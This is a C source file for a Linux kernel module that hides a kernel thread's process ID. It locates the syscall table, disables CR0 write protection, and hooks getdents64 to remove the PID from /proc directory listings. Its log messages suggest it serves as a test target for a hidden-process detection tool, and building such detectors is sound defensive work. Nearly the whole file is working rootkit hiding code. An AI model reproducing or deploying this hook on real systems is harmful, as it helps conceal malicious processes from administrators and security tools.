#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/init.h>
#include <linux/sched.h>
#include <linux/sched/signal.h>
#include <linux/dirent.h>
#include <linux/syscalls.h>
#include <linux/slab.h>
#include <linux/kthread.h>
#include <linux/delay.h>
#include <linux/version.h>
#include <linux/uaccess.h>
#include <linux/fs.h>
#include <linux/file.h>
#include <linux/kprobes.h>
#include <linux/mm.h>
#include <linux/cpu.h>

MODULE_LICENSE("GPL");
MODULE_AUTHOR("Test");
MODULE_DESCRIPTION("Process Hiding Kernel Module - For Educational Purposes Only");
MODULE_VERSION("2.0");

static struct task_struct *hidden_thread = NULL;
static pid_t hidden_pid = 0;
static int should_stop = 0;

static unsigned long *sys_call_table = NULL;
static asmlinkage long (*original_getdents64)(const struct pt_regs *);

static unsigned long cr0;

#if LINUX_VERSION_CODE >= KERNEL_VERSION(5,7,0)
static unsigned long kallsyms_lookup_name_addr = 0;

typedef unsigned long (*kallsyms_lookup_name_t)(const char *name);

struct kprobe kp = {
    .symbol_name = "kallsyms_lookup_name"
};
#endif

static unsigned long get_sys_call_table_addr(void) {
#if LINUX_VERSION_CODE >= KERNEL_VERSION(5,7,0)
    int ret;
    kallsyms_lookup_name_t kallsyms_lookup_name_func;
    
    ret = register_kprobe(&kp);
    if (ret < 0) {
        printk(KERN_ERR "hide_proc: register_kprobe failed: %d\n", ret);
        return 0;
    }
    
    kallsyms_lookup_name_func = (kallsyms_lookup_name_t)kp.addr;
    unregister_kprobe(&kp);
    
    return kallsyms_lookup_name_func("sys_call_table");
#else
    return kallsyms_lookup_name("sys_call_table");
#endif
}

static inline unsigned long read_cr0(void) {
    unsigned long val;
    asm volatile("mov %%cr0, %0" : "=r"(val));
    return val;
}

static inline void write_cr0(unsigned long val) {
    asm volatile("mov %0, %%cr0" : : "r"(val));
}

static void enable_write_protection(void) {
    write_cr0(cr0);
}

static void disable_write_protection(void) {
    cr0 = read_cr0();
    write_cr0(cr0 & ~0x10000);
}

static int is_hidden_pid(const char *name) {
    int pid;
    
    if (hidden_pid == 0) {
        return 0;
    }
    
    if (!isdigit(name[0])) {
        return 0;
    }
    
    if (kstrtoint(name, 10, &pid) != 0) {
        return 0;
    }
    
    return (pid == hidden_pid) ? 1 : 0;
}

struct linux_dirent64 {
    u64 d_ino;
    s64 d_off;
    unsigned short d_reclen;
    unsigned char d_type;
    char d_name[];
};

static asmlinkage long hooked_getdents64(const struct pt_regs *regs) {
    long ret;
    struct linux_dirent64 __user *dirent = (struct linux_dirent64 __user *)regs->si;
    struct linux_dirent64 *kdirent = NULL;
    unsigned long offset = 0;
    
    ret = original_getdents64(regs);
    
    if (ret <= 0) {
        return ret;
    }
    
    kdirent = kmalloc(ret, GFP_KERNEL);
    if (!kdirent) {
        printk(KERN_ERR "hide_proc: Failed to allocate memory for dirent\n");
        return ret;
    }
    
    if (copy_from_user(kdirent, dirent, ret)) {
        kfree(kdirent);
        return ret;
    }
    
    while (offset < ret) {
        struct linux_dirent64 *current = (struct linux_dirent64 *)((char *)kdirent + offset);
        
        if (is_hidden_pid(current->d_name)) {
            unsigned long reclen = current->d_reclen;
            printk(KERN_DEBUG "hide_proc: Hiding pid entry: %s\n", current->d_name);
            
            if (offset + reclen < ret) {
                memmove(current, (char *)current + reclen, ret - offset - reclen);
            }
            ret -= reclen;
            continue;
        }
        
        offset += current->d_reclen;
    }
    
    if (copy_to_user(dirent, kdirent, ret)) {
        printk(KERN_ERR "hide_proc: copy_to_user failed\n");
    }
    
    kfree(kdirent);
    return ret;
}

static int hidden_thread_func(void *data) {
    printk(KERN_INFO "hide_proc: Hidden thread started, PID: %d, TGID: %d\n", 
           current->pid, current->tgid);
    hidden_pid = current->pid;
    
    while (!kthread_should_stop() && !should_stop) {
        ssleep(5);
        printk(KERN_DEBUG "hide_proc: Hidden thread alive (PID: %d)\n", current->pid);
    }
    
    printk(KERN_INFO "hide_proc: Hidden thread exiting, PID: %d\n", current->pid);
    hidden_pid = 0;
    return 0;
}

static int hook_syscall(void) {
    sys_call_table = (unsigned long *)get_sys_call_table_addr();
    if (!sys_call_table) {
        printk(KERN_ERR "hide_proc: Cannot find sys_call_table\n");
        return -1;
    }
    
    printk(KERN_INFO "hide_proc: Found sys_call_table at %px\n", (void *)sys_call_table);
    
    original_getdents64 = (void *)sys_call_table[__NR_getdents64];
    printk(KERN_INFO "hide_proc: Original getdents64 at %px\n", (void *)original_getdents64);
    
    disable_write_protection();
    
    sys_call_table[__NR_getdents64] = (unsigned long)hooked_getdents64;
    
    enable_write_protection();
    
    printk(KERN_INFO "hide_proc: Hooked getdents64 syscall successfully\n");
    return 0;
}

static void unhook_syscall(void) {
    if (!sys_call_table || !original_getdents64) {
        return;
    }
    
    printk(KERN_INFO "hide_proc: Restoring original getdents64...\n");
    
    disable_write_protection();
    
    sys_call_table[__NR_getdents64] = (unsigned long)original_getdents64;
    
    enable_write_protection();
    
    printk(KERN_INFO "hide_proc: System call restored\n");
}

static int __init hide_proc_init(void) {
    int ret;
    
    printk(KERN_INFO "hide_proc: Module loading...\n");
    printk(KERN_INFO "hide_proc: Kernel version: %u.%u.%u\n", 
           (LINUX_VERSION_CODE >> 16) & 0xff,
           (LINUX_VERSION_CODE >> 8) & 0xff,
           LINUX_VERSION_CODE & 0xff);
    
    hidden_thread = kthread_run(hidden_thread_func, NULL, "hidden_test_daemon");
    if (IS_ERR(hidden_thread)) {
        printk(KERN_ERR "hide_proc: Failed to create hidden thread\n");
        return PTR_ERR(hidden_thread);
    }
    
    ssleep(1);
    
    if (hidden_pid == 0) {
        printk(KERN_ERR "hide_proc: Hidden thread PID not set\n");
        kthread_stop(hidden_thread);
        return -1;
    }
    
    printk(KERN_INFO "hide_proc: Hidden thread PID: %d\n", hidden_pid);
    
    ret = hook_syscall();
    if (ret < 0) {
        printk(KERN_WARNING "hide_proc: Failed to hook syscall. Thread will still be visible.\n");
        printk(KERN_WARNING "hide_proc: This is expected on newer kernels with stricter security.\n");
        printk(KERN_WARNING "hide_proc: The detection tool will still work via cross-validation.\n");
    }
    
    printk(KERN_INFO "\n");
    printk(KERN_INFO "=======================================\n");
    printk(KERN_INFO "hide_proc: Module loaded successfully!\n");
    printk(KERN_INFO "=======================================\n");
    printk(KERN_INFO "Hidden thread PID: %d\n", hidden_pid);
    printk(KERN_INFO "\n");
    printk(KERN_INFO "Test commands:\n");
    printk(KERN_INFO "  1. ps aux | grep %d  -> Should NOT show (if hooking works)\n", hidden_pid);
    printk(KERN_INFO "  2. ls /proc/%d       -> Should NOT exist (if hooking works)\n", hidden_pid);
    printk(KERN_INFO "  3. ls -la /proc/%d/task  -> Try to access directly\n", hidden_pid);
    printk(KERN_INFO "  4. Run detection tool: ./detect_hidden_proc -m all -t 2\n");
    printk(KERN_INFO "\n");
    printk(KERN_INFO "Unload with: rmmod hide_proc_module\n");
    printk(KERN_INFO "=======================================\n");
    
    return 0;
}

static void __exit hide_proc_exit(void) {
    printk(KERN_INFO "hide_proc: Module unloading...\n");
    
    unhook_syscall();
    
    should_stop = 1;
    
    if (hidden_thread) {
        printk(KERN_INFO "hide_proc: Stopping hidden thread (PID: %d)...\n", hidden_pid);
        kthread_stop(hidden_thread);
        hidden_thread = NULL;
        printk(KERN_INFO "hide_proc: Hidden thread stopped.\n");
    }
    
    printk(KERN_INFO "hide_proc: Module unloaded successfully.\n");
    printk(KERN_INFO "hide_proc: All resources cleaned up.\n");
}

module_init(hide_proc_init);
module_exit(hide_proc_exit);
